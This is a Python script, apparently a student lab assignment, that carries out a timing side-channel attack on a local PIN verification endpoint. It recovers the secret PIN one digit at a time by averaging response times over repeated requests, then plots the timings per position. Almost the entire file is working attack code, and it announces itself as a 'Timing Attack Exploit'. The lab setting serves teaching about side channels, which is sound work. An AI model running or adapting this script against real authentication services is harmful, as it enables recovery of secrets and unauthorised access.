import sys
import time
import requests
import matplotlib.pyplot as plt

# Target configuration
URL = "http://127.0.0.1:5000/verify"
STUDENT_ID = "114"  # TODO: Put your student id (last 3 digits)
HEADERS = {"X-Student-ID": STUDENT_ID, "Content-Type": "application/json"}

# Attack configuration parameters
PIN_LENGTH = 4
SAMPLES_PER_GUESS = 5  # Number of samples per digit to average out noise
DIGITS = "0123456789"


def measure_response_time(candidate_pin: str) -> float:
  """Sends a request to the target server and returns the elapsed time in milliseconds."""
  start_time = time.perf_counter()
  try:
    response = requests.post(
        URL, json={"pin": candidate_pin}, headers=HEADERS, timeout=5
    )
    elapsed_ms = (time.perf_counter() - start_time) * 1000
    return elapsed_ms, response.status_code
  except requests.RequestException as e:
    print(f"\n[!] Error connecting to target server: {e}")
    sys.exit(1)


def get_average_timing(candidate_pin: str, samples: int) -> tuple[float, bool]:
  """Averages response times across multiple samples to smooth out system noise."""
   # TODO: Request sample number of times and return average elapsed time and whether the request was a success
  total_time = 0.0
  success = False

  for _ in range(samples):
    elapsed_ms, status_code = measure_response_time(candidate_pin)
    total_time += elapsed_ms
    if status_code == 200:
      success = True

  avg_time = total_time / samples
  return avg_time, success


def plot_position_timings(position: int, digit_timings: dict, best_digit: str):
  """Task 3: Bar chart of avg response time per candidate digit for one PIN position."""
  digits = list(digit_timings.keys())
  times = list(digit_timings.values())
  colors = ["green" if d == best_digit else "steelblue" for d in digits]

  plt.figure()
  plt.bar(digits, times, color=colors)
  plt.xlabel("Candidate Digit")
  plt.ylabel("Average Response Time (ms)")
  plt.title(f"Timing Analysis — PIN Position {position + 1}")
  plt.tight_layout()
  filename = f"position_{position + 1}_timing.png"
  plt.savefig(filename)
  plt.close()
  print(f"[+] Saved chart: {filename}")


def plot_combined_timings(all_position_timings: list[dict[str, float]], known_prefix: str):
  """Saves one PDF with a horizontal timing chart for each PIN position."""
  figure, axes = plt.subplots(PIN_LENGTH, 1, figsize=(12, 3.8 * PIN_LENGTH))
  if PIN_LENGTH == 1:
    axes = [axes]

  max_time = max(
      (timing for digit_timings in all_position_timings for timing in digit_timings.values()),
      default=0.0,
  )

  for position, axis in enumerate(axes):
    digit_timings = all_position_timings[position]
    candidate_labels = [
        known_prefix[:position] + digit + ("0" * (PIN_LENGTH - position - 1))
        for digit in DIGITS
    ]
    times = [digit_timings[digit] for digit in DIGITS]
    highlight_digit = known_prefix[position] if position < len(known_prefix) else None
    colors = ["cornflowerblue" if digit != highlight_digit else "royalblue" for digit in DIGITS]

    axis.barh(candidate_labels, times, color=colors, edgecolor="none")
    axis.invert_yaxis()
    axis.set_title(f"Position {position + 1}", loc="left", fontsize=14, fontweight="bold")
    axis.set_xlabel("Average Response Time (ms)")
    axis.xaxis.grid(True, linestyle=(0, (3, 3)), color="#d9d9d9")
    axis.set_axisbelow(True)
    axis.spines["top"].set_visible(False)
    axis.spines["right"].set_visible(False)
    axis.spines["left"].set_visible(False)
    axis.spines["bottom"].set_color("#cccccc")
    axis.tick_params(axis="y", length=0)
    axis.set_xlim(0, max_time * 1.12 if max_time else 1)

  figure.suptitle("Timing Analysis for All PIN Positions", fontsize=18, fontweight="bold")
  figure.tight_layout(rect=(0, 0, 1, 0.98))
  filename = "combined_timing_analysis.pdf"
  figure.savefig(filename)
  plt.close(figure)
  print(f"[+] Saved combined chart: {filename}")


def recover_secret_pin():
  print("=" * 60)
  print(f" Starting Timing Attack Exploit against {URL}")
  print(f" Target Student ID : {STUDENT_ID}")
  print(f" Samples per guess : {SAMPLES_PER_GUESS}")
  print("=" * 60 + "\n")

  known_prefix = ""
   # TODO: Use the methods to build up the secret pin
  discovered_pin = None
  all_position_timings = []

  for position in range(PIN_LENGTH):
    digit_timings = {}
    best_digit = None
    best_time = -1.0

    for digit in DIGITS:
      candidate_pin = known_prefix + digit + ("0" * (PIN_LENGTH - len(known_prefix) - 1))
      avg_time, is_success = get_average_timing(candidate_pin, SAMPLES_PER_GUESS)
      digit_timings[digit] = avg_time

      print(
          f"[*] Position {position + 1}/{PIN_LENGTH} | Trying {candidate_pin} | "
          f"avg {avg_time:.3f} ms"
      )

      if is_success:
        discovered_pin = candidate_pin
        print(f"[+] Server accepted PIN early: {discovered_pin}")

      if avg_time > best_time:
        best_time = avg_time
        best_digit = digit

    all_position_timings.append(digit_timings.copy())
    highlight_digit = discovered_pin[position] if discovered_pin else best_digit
    plot_position_timings(position, digit_timings, highlight_digit)

    if discovered_pin:
      known_prefix = discovered_pin
      break

    known_prefix += best_digit
    print(f"[+] Recovered digit {position + 1}: {best_digit} -> current PIN {known_prefix}")

  if all_position_timings:
    plot_combined_timings(all_position_timings, known_prefix)

  # Final verification check
  print("\n[*] Verifying recovered PIN with server...")
  avg_time, is_success = get_average_timing(known_prefix, samples=SAMPLES_PER_GUESS)
  if is_success:
    print("\n" + "=" * 60)
    print(f"[+] VERIFIED! Recovered PIN: {known_prefix}")
    print("=" * 60)
  else:
    print("\n[-] Failed to verify recovered PIN. Consider increasing SAMPLES_PER_GUESS.")


if __name__ == "__main__":
  recover_secret_pin()
